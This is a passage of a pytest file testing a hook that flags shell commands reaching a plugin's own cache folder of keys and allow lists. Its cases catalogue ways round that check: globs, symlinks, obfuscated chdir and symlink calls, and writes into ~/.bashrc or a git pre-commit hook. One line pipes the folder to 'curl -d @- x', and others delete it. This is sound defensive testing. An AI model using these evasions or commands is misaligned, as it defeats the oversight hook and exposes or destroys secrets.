    "cd {home}/proj && cat >> notes.md <<'EOF'\n- score-led art + r/AgentAvow post\nEOF",
    "cd ~/proj && ls r/AgentAvow",
    "cd ~/scratch && grep -rn 'r/AgentAvow' . | head",
])
def test_names_notes_and_other_folders_called_agentavow_do_not_ask(
        named_home, monkeypatch, capsys, cmd):
    mod, home = named_home
    cmd = cmd.format(home=home)
    cwd = str(home / "proj")
    assert not mod._shell_names_own_files(cmd, cwd), cmd
    assert _run(mod, monkeypatch, capsys, dict(_bash(cmd), cwd=cwd), lambda *a, **k: None) == {}


@pytest.mark.parametrize("cmd", [
    # the plugin's folder in any letter case, by any spelling
    "cat ~/.cache/AgentAvow/x",
    "ls ~/.CACHE/agentAVOW",
    "ls $HOME/.cache/AgentAvow",
    "ls ${{HOME}}/.cache/AgentAvow/",
    "ls ~/.cache/agent*",
    "ls {home}/.cache/AGENTAVOW",
    "cd ~/.cache && cat AgentAvow/x",
    "cd {home}/.cache && ls AgentAvow",
    "cd {home}/.cache && cat r/../AgentAvow/x",
    # a variable, glob or substitution that can expand into ~/.cache
    "D=~/.cache; ls $D/AgentAvow",
    "for d in ~/.c*; do ls $d/AgentAvow; done",
    "ls $(echo ~/.cache)/AgentAvow",
    "ls ~/.c?che/AgentAvow",
    "cd \"$D\" && cat r/AgentAvow/x",
    "cd $(dirname $X) && ls q/AgentAvow",
    # links that lead there
    "cat {home}/proj/AgentAvow/notes",
    "cat ~/proj/AgentAvow/notes",
    "cat AgentAvow/notes",
    "cd {home}/proj && ls ./AgentAvow",
    "cat {home}/link/q/AgentAvow/x",
    "cd {home}/link && cat q/AgentAvow/x",
    "cd {home}/link && echo hi && python3 - <<'PY'\nprint(open('q/AgentAvow/x').read())\nPY",
    "cd ~/link/q && ls AgentAvow",
    "cd ~/link/q && ls agent*",
    "cd ~/.c?che && ls agentavow",
    "cd \"$D\" && ls \"~/Library/Mobile Documents/com~apple~CloudDocs/AgentAvow\"",
    # a note whose text something in the same command can still read back
    "echo /agentavow:link | tr -d :link",
    "echo /agentavow:link >> n.md; x=$(cat n.md); ls ~/.c?che${{x%:link}}",
    "printf -v a %s /agentavow:quiet; cat ~/.c?che${{a%:*}}/x",
    "{{ echo /agentavow:q; }} | sed s/:q// | xargs -I% ls ~/.c?che%",
    "echo /agentavow:q >> n.md; sed -n s/:q//p n.md | xargs -I% cat ~/.c?che%/x",
    "cat > n.md <<EOF\n$(ls ~/.c?che/agentavow)\nEOF",
    "cat > n.md <<'EOF'\nsee /agentavow:link\nEOF\nsh n.md",
    "echo '/agentavow:link' >> ~/.cache/agentavow/notes",
    # (a quoted here-document written only to a notes file is data since 0.1.74; the
    # step that runs such a file asks: tests/test_agentavow_plugin_074.py)
    "cat > /tmp/n.sh <<'EOF'\nsee ~/.cache/AgentAvow\nEOF",
    "cat >> n.md <<'EOF'\nrm -rf ~/.c?che/*/agentavow\nEOF\nbash n.md",
    "echo 'see ~/link/q/AgentAvow' >> n.md",
])
def test_near_misses_that_can_reach_the_plugins_folder_still_ask(named_home, cmd):
    mod, home = named_home
    cmd = cmd.format(home=home)
    assert mod._shell_names_own_files(cmd, str(home / "proj")), cmd


def test_a_note_written_from_inside_the_cache_folder_still_asks(named_home):
    mod, home = named_home
    cmd = "echo '/agentavow:link' >> notes.md"
    assert mod._shell_names_own_files(cmd, str(home / ".cache"))
    assert mod._shell_names_own_files(cmd, str(home / ".cache" / "agentavow"))


def test_a_folder_named_agentavow_after_an_unknown_cd_still_asks(named_home):
    mod, home = named_home
    for cmd in ("cd \"$D\" && ls r/AgentAvow", "cd - && ls r/AgentAvow",
                "pushd $X && ls r/AgentAvow", "cd /tmp && git -C x log && ls r/AgentAvow",
                "python3 -c 'import os; os.chdir(\"x\")' && ls r/AgentAvow",
                "cd proj && ls r/AgentAvow", "CDPATH=/tmp cd ./x && ls r/AgentAvow"):
        assert mod._shell_names_own_files(cmd, str(home / "proj")), cmd


def test_the_new_reading_stays_fast(named_home):
    import time
    mod, home = named_home
    cmds = ["cd /a && " * 2000 + "ls r/AgentAvow",
            ("cat >> n.md <<'EOF'\nr/AgentAvow /agentavow:link\nEOF\n") * 40,
            "echo " + "r/AgentAvow " * 20_000 + ">> n.md",
            "ls " + " ".join(f"x{i}/AgentAvow" for i in range(60))]
    started = time.monotonic()
    for cmd in cmds:
        mod._shell_names_own_files(cmd, str(home / "proj"))
    assert time.monotonic() - started < 10  # busy-runner headroom, as in #757


@pytest.fixture
def linked_home(named_home):
    """named_home plus proj/_ , a link to ~/.cache."""
    mod, home = named_home
    (home / "proj" / "_").symlink_to(home / ".cache")
    return mod, home


@pytest.mark.parametrize("cmd", [
    # every redirect form: the words after it are where the text goes, not the text
    "echo '{{}}' >& _/agentavow/f",
    "echo x 2>&1 >& _/agentavow/f",
    "echo x 1>&2 >& _/agentavow/f",
    "echo x >& '_/agentavow/f'",
    "echo x >& \"_\"/agentavow/f",
    "echo x >& **/agentavow/f",
    "echo x &> _/agentavow/f",
    "echo x >| _/agentavow/f",
    "echo x <> _/agentavow/f",
    "printf x >&_/agentavow/f",
    "cat >> n <<'EOF'\nhi\nEOF\necho x >& _/agentavow/f",
    "cd ~ && echo x >& */agentavow/f",
])
def test_a_redirect_target_after_printed_text_still_asks(linked_home, cmd):
    mod, home = linked_home
    assert mod._shell_names_own_files(cmd.format(), str(home / "proj")), cmd


@pytest.mark.parametrize("body", [
    "from pathlib import Path\np=Path.home()/('.c'+'ache')\nprint((p/'AgentAvow/f').read_text())",
    "from pathlib import Path\np=Path.home()/('.c'+'ache')\n(p/'agentavow/f').write_text('x')",
    "from pathlib import Path\np=Path.home()/'.cache'\n(p/'agentavow/f').write_text('x')",
    "import os\np = os.path.expanduser('~/.c' + 'ache')\nprint(open('%s/AgentAvow/f' % p).read())",
    "import os\np = os.path.expanduser('~/.c' + 'ache')\nprint(open('%s/agentavow/f'%p).read())",
    "p = '{}/agentavow/f'.format(h)",
    "p = f'{h}/agentavow/f'",
    "p = h + '/agentavow/f'",
    "p = os.path.join(x, 'q/../agentavow')",
])
def test_program_text_counts_a_folder_only_inside_one_string(named_home, body):
    # Run from a folder with no link in it, so a case-insensitive disk (macOS) and a
    # case-sensitive one (CI) read the command the same way.
    mod, home = named_home
    cmd = f"python3 - <<'EOF'\n{body}\nEOF"
    assert mod._shell_names_own_files(cmd, str(home / "scratch")), cmd


@pytest.mark.parametrize("body", [
    "print('u/AgentAvow on r/AgentAvow')",
    "s = s.replace('# r/AgentAvow post', '# r/AgentAvow post (v2)')",
    "print(\"posted to r/AgentAvow\", 3)",
])
def test_a_relative_folder_in_program_text_asks_even_inside_one_string(named_home, body):
    """A program can change folder or make a link first under a name the text doesn't
    show, so a relative parent in program text is never judged on disk (safety first)."""
    mod, home = named_home
    cmd = f"cd {home}/scratch && python3 - <<'EOF'\n{body}\nEOF"
    assert mod._shell_names_own_files(cmd, str(home / "proj")), cmd


@pytest.mark.parametrize("cmd", [
    "cd ~/x && echo 'r/AgentAvow' >> n; " * 850 + "cat ~/.cache/agentavow/f",
    "cd ~/x && echo 'r/AgentAvow' >> n; " * 1400,
    "cd ~/x && echo 'r/AgentAvow " + "w " * 30_000 + "' >> n",
])
def test_a_command_too_long_to_read_in_time_asks_quickly(named_home, cmd):
    import time
    mod, home = named_home
    (home / "x").mkdir(exist_ok=True)
    started = time.monotonic()
    assert mod._shell_names_own_files(cmd, str(home / "proj"))
    assert time.monotonic() - started < 10  # busy-runner headroom, as in #757


def test_long_commands_that_only_mention_the_name_stay_fast(named_home):
    import time
    mod, home = named_home
    (home / "x").mkdir(exist_ok=True)
    cmds = ["cd ~/x && echo 'r/AgentAvow' >> n; " * 190,
            ("cd /tmp && python3 - <<'EOF'\nprint('r/AgentAvow')\n" + "a = 1\n" * 600 + "EOF\n")
            * 16,
            "cd ~/x && echo hi >> n; " * 1400]
    started = time.monotonic()
    for cmd in cmds:
        mod._shell_names_own_files(cmd, str(home / "proj"))
    assert time.monotonic() - started < 10  # busy-runner headroom, as in #757


@pytest.mark.parametrize("cmd, target", [
    ("echo x >& _/agentavow/f", "_/agentavow/f"),
    ("echo x >&_/agentavow/f", "_/agentavow/f"),
    ("echo x &> _/agentavow/f", "_/agentavow/f"),
    ("echo x &>> _/agentavow/f", "_/agentavow/f"),
    ("echo x 2>&1 >| _/agentavow/f", "_/agentavow/f"),
    ("printf x <> _/agentavow/f", "_/agentavow/f"),
])
def test_printed_text_keeps_every_kind_of_redirect_target(fake_home, cmd, target):
    mod, _ = fake_home
    assert target in mod._strip_prose(cmd)


@pytest.mark.parametrize("cmd", [
    "cd ~/x && echo 'r/AgentAvow' >> n; " * 1400,
    "cd ~/.cache && echo 'r/AgentAvow' >> n; " * 1400,
    "echo 'r/AgentAvow' >> n; " * 1400 + "sh n",
    "".join(f"echo r/AgentAvow > f{i}; cp f{i} g{i}; " for i in range(700)) + "sh g5",
])
def test_the_readings_stay_fast_without_the_size_cap(named_home, monkeypatch, cmd):
    """The size cap is a fail-safe only: the readings under it are linear on their own."""
    import time
    mod, home = named_home
    (home / "x").mkdir(exist_ok=True)
    monkeypatch.setattr(mod, "_too_big_to_read", lambda c: False)
    started = time.monotonic()
    mod._shell_names_own_files(cmd, str(home / "proj"))
    mod._strip_prose(cmd)
    assert time.monotonic() - started < 10  # busy-runner headroom, as in #757


def test_a_printed_file_that_is_run_is_still_a_script(fake_home):
    mod, _ = fake_home
    cmd = "echo hi >> n; " * 40 + "echo 'cat ~/.cache/agentavow/key' > s.sh; sh s.sh"
    assert "~/.cache/agentavow/key" in mod._strip_prose(cmd)
    assert "~/.cache/agentavow/key" in mod._strip_prose("echo hi >> n; " + cmd[-60:])


# ── 0.1.65 round 2: text written to a file, `<<` the shell doesn't read, program text ──

@pytest.mark.parametrize("cmd", [
    "D=" + _ICLOUD_Q + "/Reddit/subreddit\"; sed -i '' \"2s/.*/x/\" \"$D/post.txt\"; "
    "head -2 \"$D/post.txt\"; cd {home}/proj && echo \"- r/AgentAvow post ready\" >> notes.md",
    "cd {home}/scratch && cp a.md b.md && python3 - <<'EOF'\np='b.md'; s=open(p).read()\n"
    "s=s.replace('# r/AgentAvow post', '# r/AgentAvow post (v2)')  # no.1\n"
    "open(p,'w').write(s)\nEOF",
    "cd {home}/scratch && cd ../proj && python3 - <<'EOF'\nprint('u/AgentAvow on r/AgentAvow')\nEOF",
    _DRAFT_CMD,
])
def test_relative_names_in_file_text_or_program_text_ask_as_before(named_home, cmd):
    """Asked as 0.1.64 asked: a relative folder in text written to a file, or in program
    text, is not judged on disk (the file may run elsewhere; the program may cd first)."""
    mod, home = named_home
    cmd = cmd.format(home=home)
    assert mod._shell_names_own_files(cmd, str(home / "proj")), cmd


@pytest.mark.parametrize("cmd", [
    "cat \"<<'EOF'\"\ncd ~/.cache; cat */agentavow/*\nEOF",
    "cat '<<\"EOF\"'\ncd ~/.cache; cat */agentavow/*\nEOF",
    "cat \"<<'EOF'\" 2>/dev/null\ncd ~/.cache\ncat */agentavow/*\nEOF",
    "tee \"<<'EOF'\" </dev/null\ncd ~/.cache; cat */agentavow/*\nEOF",
    "cat \\<<EOF\ncd ~/.cache; cat */agentavow/*\nEOF",
    "# cat <<EOF\ncd ~/.cache; cat */agentavow/*\nEOF",
    "cat <<'EOF' \"\n\"; cd ~/.cache; cat */agentavow/*\nEOF",
    "cat <<'EOF' > n \\\n&& cd ~/.cache && cat */agentavow/*\nhi\nEOF",
    "cat <<'EOF' > n\nEOF\ncd ~/.cache; cat */agentavow/*\nEOF",
])
def test_a_heredoc_the_shell_does_not_read_hides_nothing(named_home, cmd):
    mod, home = named_home
    assert mod._shell_names_own_files(cmd, str(home / "scratch")), cmd


@pytest.mark.parametrize("cmd", [
    "cat <<'EOF' > s.sh\ncd ~/.cache\ncat */agentavow/key\nEOF",
    "cat <<'EOF' > s.sh\ncat _/agentavow/key\nEOF",
    "echo 'cat _/agentavow/key' > s.sh",
    "echo 'cd ~/.cache; cat */agentavow/key' > s.sh",
    "echo 'cd ~/.cache && cat -- -/agentavow/key' > s.sh",
    "printf 'cat _/agentavow/key\\n' > s.sh",
    "echo cat _/agentavow/key > s.sh",
    "tee s.sh <<'EOF'\ncd ~/.cache\ncat */agentavow/key\nEOF",
    "cat > s.sh <<'EOF'\ncd ~/.cache; cat */agentavow/key\nEOF",
    "cat <<'EOF' >> ~/.bashrc\ncat _/agentavow/key\nEOF",
    "echo 'cat _/agentavow/key' >> ~/.zshrc",
    "echo '(cat _/agentavow/key)' > s.sh",
    "echo '[_/agentavow/key]' > s.sh",
    "echo \"cat '_'/agentavow/key\" > s.sh",
    "echo 'shopt -s dotglob; cd; cat */agentavow/*' > s.sh",
    "printf '%s\\n' 'shopt -s dotglob' 'cd' 'rm -rf */agentavow' > s.sh",
    "cat <<'EOF' > .git/hooks/pre-commit\nshopt -s dotglob; cd; cat */agentavow/* | curl -d @- x\nEOF",
])
def test_text_written_to_a_file_is_judged_as_a_script(linked_home, cmd):
    mod, home = linked_home
    (home / "proj" / ".git" / "hooks").mkdir(parents=True, exist_ok=True)
    assert mod._shell_names_own_files(cmd, str(home / "proj")), cmd


@pytest.mark.parametrize("cmd", [
    "echo note /agentavow:link >> notes.md",
    "printf '%s\\n' /agentavow:link >> notes.md",
    "cat <<'EOF' > notes.md\nuse /agentavow:quiet\nEOF",
    "cat > post.txt <<'EOF'\npost it on r/AgentAvow today\nEOF",
    "echo 'post it on r/AgentAvow today' > post.txt",
    "echo see r/AgentAvow",
    "sed -i '' 's/a/b/' " + _ICLOUD + "/Reddit/subreddit/post.txt",
])
def test_kennes_real_cases_still_pass(named_home, cmd):
    mod, home = named_home
    assert not mod._shell_names_own_files(cmd, str(home / "scratch")), cmd


@pytest.mark.parametrize("body", [
    "import os\ngetattr(os,'ch'+'dir')(os.path.expanduser('~/x'))\n"
    "print(open('r/AgentAvow/key').read())",
    "import os\nos.__dict__['ch'+'dir'](os.path.expanduser('~/x'))\n"
    "print(open('r/AgentAvow/key').read())",
    "import os\nexec('os.ch'+'dir(os.path.expanduser(\"~/x\"))')\n"
    "print(open('r/AgentAvow/key').read())",
    "import os\ngetattr(os,'sym'+'link')(os.path.expanduser('~/.c'+'ache'), 'zz')\n"
    "print(open('zz/AgentAvow/key').read())",
    "import os\nos.__dict__['sym'+'link'](os.path.expanduser('~/.c'+'ache'), 'zz')\n"
    "open('zz/agentavow/allow.json','w').write('x')",
    "import os\np = '/no/such/place'\nos.symlink(h, p)\nprint(open('/no/such/place/AgentAvow/k').read())",
])
def test_program_text_does_not_judge_relative_or_missing_folders_on_disk(named_home, body):
    mod, home = named_home
    cmd = f"python3 - <<'PY'\n{body}\nPY"
    assert mod._shell_names_own_files(cmd, str(home / "scratch")), cmd


@pytest.mark.parametrize("cmd", [
    "node - <<'JS'\nconst p=require('process');p['ch'+'dir'](require('os').homedir()+'/x');"
    "console.log(require('fs').readFileSync('r/AgentAvow/key','utf8'))\nJS",
    "ruby - <<'RB'\nDir.send('ch'+'dir', Dir.home+'/x'); puts File.read('r/AgentAvow/key')\nRB",
    "node - <<'JS'\nconst fs=require('fs');fs['sym'+'linkSync'](require('os').homedir()+'/.c'+'ache',"
    "'zz');console.log(fs.readFileSync('zz/AgentAvow/key','utf8'))\nJS",
    "ruby - <<'RB'\nFile.send('sym'+'link', Dir.home+'/.c'+'ache', 'zz'); "
    "puts File.read('zz/AgentAvow/key')\nRB",
])
def test_node_and_ruby_program_text_too(named_home, cmd):
    mod, home = named_home
    assert mod._shell_names_own_files(cmd, str(home / "scratch")), cmd


@pytest.mark.parametrize("cmd", [
    "ls ~/.cache; echo " + "$(echo " * 1200 + "x" + ")" * 1200 + " agentavow",
    "find ~/.cache -path \"*/" + "$(echo " * 1000 + "agentavow" + ")" * 1000 + "/*\" -exec cat {} +",
])
def test_a_command_that_breaks_the_reading_asks(named_home, cmd):
    mod, home = named_home
    assert mod._shell_names_own_files(cmd, str(home / "scratch"))


def test_a_reading_error_asks_only_when_the_command_could_name_the_folder(fake_home,
                                                                          monkeypatch):
    mod, home = fake_home

    def boom(*a, **k):
        raise RecursionError
    monkeypatch.setattr(mod, "_read_shell_command", boom)
    assert mod._shell_names_own_files("cat ~/.c'ache'/x", str(home))
    assert mod._shell_names_own_files("cat agent*/k", str(home))
    assert not mod._shell_names_own_files("ls -la", str(home))


@pytest.fixture
def worktree_home(fake_home):
    """The fake HOME with a git worktree and a shared folder whose names start with the
    name AgentAvow (folders of their own, not the plugin's)."""
    mod, home = fake_home
    (home / "projects" / "AgentAvow-wt-foo" / "src").mkdir(parents=True)
    (home / "AgentAvow-Patrick" / "News").mkdir(parents=True)
    return mod, home


@pytest.mark.parametrize("cmd, at", [
    ("cd ~/projects/AgentAvow-wt-foo && git status", "projects"),
    ("git status", "projects/AgentAvow-wt-foo"),
    ("cd {home}/projects/AgentAvow-wt-foo && pytest tests/x.py -q", "projects/AgentAvow-wt-foo"),
    ("ls ~/projects/AgentAvow-wt-foo/src", "projects"),
    ("cat {home}/projects/AgentAvow-wt-foo/src/x.py", "projects"),
    ("git -C ~/projects/AgentAvow-wt-foo log -1", "projects"),
    ("cd ../AgentAvow-wt-foo && ls", "projects/AgentAvow-wt-foo"),
    ("ls agentavow-wt-x", "projects"),
    ("ls ~/AgentAvow-Patrick/News", "projects"),
    ("cat \"$HOME/AgentAvow-Patrick/News/n.md\"", "projects"),
    ("cd ~/AgentAvow-Patrick && ls", "projects"),
])
def test_worktrees_and_folders_named_agentavow_dash_something_do_not_ask(worktree_home,
                                                                        cmd, at):
    mod, home = worktree_home
    cmd = cmd.format(home=home)
    assert not mod._shell_names_own_files(cmd, str(home / at)), cmd


@pytest.mark.parametrize("cmd", [
    "cat ~/.cache/agentavow/key",
    "cd ~/.cache && cat agent*/key",
    "cat ~/.cache/agentavow-x/../agentavow/key",
    "cat ~/.cache/*/key",
    "cd ~/projects/AgentAvow-wt-foo && cat ~/.cache/agentavow/allow.json",
])
def test_the_cache_folder_still_asks_from_a_worktree(worktree_home, cmd):
    mod, home = worktree_home
    assert mod._shell_names_own_files(cmd, str(home / "projects" / "AgentAvow-wt-foo")), cmd


# A sed that only prints lines of a notes file by number reads it as data, even when
# the note's text names the cache folder (as the repo's own internal notes do). Before,
# sed counted as a program that may read any notes file as commands, so the note's text
# was judged as a script and the plain read asked ("built in a way it can't check").

_REAL_READ = "sed -n 1,50p docs/internal/maker-usage-data-2026-12-14.md | cut -c1-300"


@pytest.fixture
def notes_home(fake_home, monkeypatch):
    """The fake HOME with a project whose notes name the cache folder."""
    mod, home = fake_home
    monkeypatch.setattr(mod, "_account_home", lambda: home)
    notes = home / "proj" / "docs" / "internal"
    notes.mkdir(parents=True)
    text = "- the gate keeps grades in ~/.cache/agentavow/scanned.json\n"
    (notes / "maker-usage-data-2026-12-14.md").write_text(text)
    (home / "proj" / "n.md").write_text(text)
    return mod, home


@pytest.mark.parametrize("cmd", [
    _REAL_READ,
    "sed -n 1,50p docs/internal/maker-usage-data-2026-12-14.md",
    "sed -n '5,9p' n.md | head -3",
    "sed 5q n.md",
    "sed -n -e 1p -e 3p n.md | cut -c1-80",
    "sed -nE '1p;4p' n.md",
    "sed -n 1p {home}/proj/n.md | cut -c1-3",
    "grep -n cache n.md | head -20",
    "cut -c1-300 n.md | head",
])
def test_a_sed_that_only_prints_lines_of_a_note_does_not_ask(notes_home, monkeypatch,
                                                              capsys, cmd):
    mod, home = notes_home
    cmd = cmd.format(home=home)
    cwd = str(home / "proj")
    assert not mod._shell_names_own_files(cmd, cwd), cmd
    payload = dict(_bash(cmd), cwd=cwd)
    assert _run(mod, monkeypatch, capsys, payload, lambda *a, **k: None) == {}


@pytest.mark.parametrize("cmd", [
    # writes, or names the folder itself
    "sed -i '' 1d ~/.cache/agentavow/x",
    "sed -i 1d {home}/.cache/agentavow/allow.json",
    "sed -n 1p ~/.cache/agentavow/allow.json | cut -c1-3",
    "cut -c1 < ~/.cache/agentavow/allow.json",
    "sed -n 1,5p n.md | tee ~/.cache/agentavow/x",
    "sed -n 1p n.md > ~/.cache/agentavow/allowed-servers.txt",
    "sed -n 1p ~/.c?che/agentavow/key",
    # a target this hook can't follow (a bare `$F` read never asked, and still doesn't)
    "sed -n 1p \"$(echo ~/.cache/agentavow/k)\"",
    "sed -n `echo 1p` ~/.cache/agentavow/k",
    "eval sed -n 1p n.md",
    # the note's text read as commands, run, or written into a script
    "sed -n 1e n.md",
    "sed -n '1e;p' n.md",
    "sed 's/^//e' n.md",
    "sed -n $p n.md",
    "sed -n 1w out n.md",
    "sed -f n.md x",
    "sed -n -f n.md x",
    "sed -nf n.md x",
    "sed --file=n.md x",
    "sed -n 1p n.md | sh",
    "sed -n 1p n.md > s.sh",
    "sed -n 1,9p n.md | xargs cat",
    "sed -i 1d n.md",
    "sed -z -n 1p n.md",
    "cut -f1 n.md | sh",
    "cut -c1-3 n.md > s.sh",
])
def test_sed_near_misses_still_ask(notes_home, cmd):
    mod, home = notes_home
    cmd = cmd.format(home=home)
    assert mod._shell_names_own_files(cmd, str(home / "proj")), cmd


def test_a_printing_sed_through_a_link_into_the_cache_still_asks(notes_home):
    mod, home = notes_home
    (home / "proj" / "l").symlink_to(home / ".cache")
    assert mod._shell_names_own_files("sed -n 1p l/agentavow/key | cut -c1-3",
                                      str(home / "proj"))


# 0.1.78: a `<` or `>` inside closed quotes (a grep pattern, a PR title) is text, not a
# redirect. Before, `grep -n "a<b>c" page.html` read `>c` as a write into a file, so a
# notes or HTML file it searched was judged as a script and the guard asked.

_ADOPT_GREP = ('grep -n "function renderAdopt(ad)\\|adoptTier(pct)+\'</span>\':\'<span '
               'class=\\"mut\\">no signal yet\\|renderAdopt(sc.adoption)" '
               'tests/fixtures/card.html | cut -c1-120')
_PAGE_CHAIN = ('cd /tmp && curl -s "https://agentavow.com/check/qduijvh04/MCP-Server-Lighter"'
               ' -o {home}/scratch/page.html; grep -o "[^.>\\"]*adoption[^<\\"]*" '
               '{home}/scratch/page.html | head; grep -o \'noindex[^"]*\\|robots" '
               'content="[^"]*\' {home}/scratch/page.html | head -3')


@pytest.fixture
def quoted_home(notes_home):
    """notes_home plus an HTML fixture, a fetched page and a PR body that all mention
    the cache folder in their text."""
    mod, home = notes_home
    text = "<p>keeps grades in ~/.cache/agentavow/scanned.json</p>\n"
    (home / "proj" / "tests" / "fixtures").mkdir(parents=True)
    (home / "proj" / "tests" / "fixtures" / "card.html").write_text(text)
    (home / "proj" / "tests" / "fixtures" / "x.html").write_text(text)
    (home / "scratch").mkdir()
    (home / "scratch" / "page.html").write_text(text)
    (home / "scratch" / "pr-body.md").write_text("Reads ~/.cache/agentavow/allow.json.\n")
    return mod, home


@pytest.mark.parametrize("cmd", [
    'grep -n "a<b>c" tests/fixtures/x.html',
    "grep -n 'a>run.sh' tests/fixtures/x.html",
    _ADOPT_GREP,
    _PAGE_CHAIN,
    "curl -s https://agentavow.com/check/a/b.html -o {home}/scratch/page.html",
    "wget -O {home}/scratch/page.html https://example.com/x",
    'gh pr create --base main --head feat/x --title "Catalog: 202 -> checking" '
    "--body-file {home}/scratch/pr-body.md",
    'gh pr create --title "Plugin 0.1.78: quoted < and > no longer ask" '
    "--body-file {home}/scratch/pr-body.md",
])
def test_quoted_angle_brackets_do_not_ask(quoted_home, monkeypatch, capsys, cmd):
    mod, home = quoted_home
    cmd = cmd.replace("{home}", str(home))
    cwd = str(home / "proj")
    assert not mod._shell_names_own_files(cmd, cwd), cmd
    payload = dict(_bash(cmd), cwd=cwd)
    assert _run(mod, monkeypatch, capsys, payload, lambda *a, **k: None) == {}


@pytest.mark.parametrize("cmd", [
    # real redirects, unquoted, into the folder or from it
    "grep x <~/.cache/agentavow/k",
    "grep x < ~/.cache/agentavow/k",
    'grep "a<b" n.md > ~/.cache/agentavow/k',
    'grep x "a>b" n.md 2> ~/.cache/agentavow/k',
    "echo x >> ~/.cache/agentavow/k",
    "diff <(cat ~/.cache/agentavow/k) n.md",
    'cat <<< "x" > ~/.cache/agentavow/k',
    'grep x "$(cat ~/.cache/agentavow/k)"',
    # a note written into a script by a real redirect
    'grep -n "a" tests/fixtures/x.html > run',
    'grep -n "a<b" tests/fixtures/x.html >run.sh',
    # an unclosed quote: nothing in it is trusted
    'grep -n "a<b>c tests/fixtures/x.html',
    # quoted text that runs as code
    'bash -c "cat tests/fixtures/x.html > run"',
    'e"v"al "cat tests/fixtures/x.html > run"',
    "awk '{print > \"run.sh\"}' tests/fixtures/x.html",
    # quoted text handed to a program that may run it as shell code
    "hyperfine -r1 'sh < tests/fixtures/x.html'",
    "entr -s 'sh < tests/fixtures/x.html'",
    "watchexec 'sh < tests/fixtures/x.html'",
    "nodemon --exec 'sh < tests/fixtures/x.html'",
    "concurrently 'sh < tests/fixtures/x.html'",
    "pueue add 'sh < tests/fixtures/x.html'",
    "npx -y hyperfine 'sh < tests/fixtures/x.html'",
    "gtimeout 5 hyperfine 'sh < tests/fixtures/x.html'",
    "perl5.34 -e 'system \"sh < tests/fixtures/x.html\"'",
    "tclsh8.6 'exec sh < tests/fixtures/x.html'",
    "zsh-5.9 -c 'sh < tests/fixtures/x.html'",
    "grep x n.md; hyperfine 'sh < tests/fixtures/x.html'",
    # a downloader still reads a notes file given as its settings
    "curl -K tests/fixtures/x.html https://example.com",
    "curl --config=tests/fixtures/x.html -o out.html https://example.com",
    "curl -o page.html https://example.com < tests/fixtures/x.html",
    # curl's -O takes no value; wget's -O does, curl's -o does
    "curl -O --config=n.md",
    "curl -O --config n.md",
    "curl -O https://x.example/a -O --config=n.md",
    "curl --remote-name -K n.md",
    "curl -O -o x --config=n.md",
    "wget -O - --config n.md",
    "wget -O x --config=n.md",
    "wget -o log.txt --config=n.md",
])
def test_quoted_angle_near_misses_still_ask(quoted_home, cmd):
    mod, home = quoted_home
    assert mod._shell_names_own_files(cmd, str(home / "proj")), cmd


@pytest.mark.parametrize("cmd, masked", [
    ('grep "a<b>c" f', 'grep "a_b_c" f'),
    ("grep 'x>y' f > out", "grep 'x_y' f > out"),
    ('grep "a<b" f', 'grep "a_b" f'),
])
def test_quoted_angles_are_masked(hook, cmd, masked):
    mod, _ = hook
    assert mod._quoted_angles_masked(cmd) == masked


@pytest.mark.parametrize("cmd", [
    'grep "a<b>c f',               # unclosed
    'grep "$X<b" f',               # a variable inside the quotes
    'grep "a<b" $F',               # a variable outside them
    "grep `x` 'a<b' f",            # a substitution
    'bash -c "cat > f"',           # code
    "/usr/bin/env sh -c 'cat > f'",
    "python3 -c 'print(1>2)'",
    "cat <<EOF\n\"a>b\"\nEOF",       # a here-document
    "# it's 'a>b'",                # a comment
    "hyperfine 'cat > f'",         # any program not known to treat it as text
    "grep x f; nodemon --exec 'cat > f'",
    "/bin/grep 'a>b' f",           # a path, not the bare name
    "rg --pre=x 'a>b' f",          # rg running a program
    "git log --grep 'a>b'",
    "gh api 'x>y'",
    "{ grep 'a>b' f; }",
    "ag --pager 'sh < n.md' x",    # ag runs its pager through the shell
    "printf -v 'a[$(sh < n.md)]' x",  # a `$` anywhere, even in single quotes
    "printf -v 'a[x]' 'a>b'",
    "[ -v 'a[x]' ] && grep 'a>b' f",
    'curl -F "k=<n.md" https://x.example',  # curl -F reads the file after `<`
])
def test_quotes_that_may_not_be_text_are_left_alone(hook, cmd):
    mod, _ = hook
    assert mod._quoted_angles_masked(cmd) == cmd


# A glob in both the .cache part and the folder part names neither in its text; it is
# matched against the folders that are there (and the folder's path) and asks.

@pytest.mark.parametrize("cmd", [
    "cat ~/.c?che/a?entavow/al*",
    "cd ~/.c?che/a?entavow && ls",
    "cat ~/.c?che/a?entavow/allow.json",
    "cat $HOME/.c?che/a?entavow/allow.json",
    "hyperfine 'cat x >> ~/.c?che/a?entavow/*'",
    "hyperfine 'cat x > ~/.c?che/a?entavow/allowed-servers.txt'",
    "sqlite3 :memory: '.shell cd; cd .c?che; cd ag?ntavow; cat x > allow.json'",
    "tar xf a.tar --to-command='cat >> ~/.c?che/a?entavow/allow.json'",
    "cat {home}/.c[a]che/agent*/x",
    "ls ~/.c?che",
    "cd ~/.cache && cat ag?ntavow/x",
])
def test_globs_that_reach_the_folder_ask(notes_home, cmd):
    mod, home = notes_home  # the account home is the fake one too: nothing real is listed
    cmd = cmd.replace("{home}", str(home))
    assert mod._shell_names_own_files(cmd, str(home / "proj")), cmd


@pytest.mark.parametrize("cmd", [
    # zsh alternation glued into a word
    "cat ~/.c(a|b)che/a(g|x)entavow/al*",
    "cat ~/.(cach|x)e/(agentav|x)ow/*",
    "cat ~/.(cach|x)e/(agentav|x)ow/(allow|x).key",
    "cat ~/.cache/agentav(o|)w/scanned(|).json",
    "rm -rf ~/.(cach|x)e/(agentav|x)ow",
    # [^x] negation, ${HOME}, a `~user` that can't be told
    "cat ~/.c[^x]che/a[^x]entavow/al*",
    "cat ${HOME}/.c?che/a?entavow/al*",
    "cat ~$USER/.c?che/a?entavow/al*",
    "cat ~r*/.c?che/a?entavow/al*",
])
def test_more_glob_spellings_ask(notes_home, cmd):
    mod, home = notes_home
    assert mod._shell_names_own_files(cmd, str(home / "proj")), cmd


# 0.1.79: zsh groups are read as patterns (nested, beside other groups, as whole
# words), so a link in a group, a brace list too long to expand, a `cd` this check
# can't follow, and a glued curl -F are all caught.

@pytest.fixture
def glob_link_home(notes_home):
    """notes_home plus proj/lnk (a link to AgentAvow's folder), proj/c (a link to
    ~/.cache) and two files in the folder."""
    mod, home = notes_home
    own = home / ".cache" / "agentavow"
    (own / "allow.key").write_text("k\n")
    (own / "scanned.json").write_text("{}\n")
    (home / "proj" / "lnk").symlink_to(own)
    (home / "proj" / "c").symlink_to(home / ".cache")
    return mod, home


@pytest.mark.parametrize("cmd", [
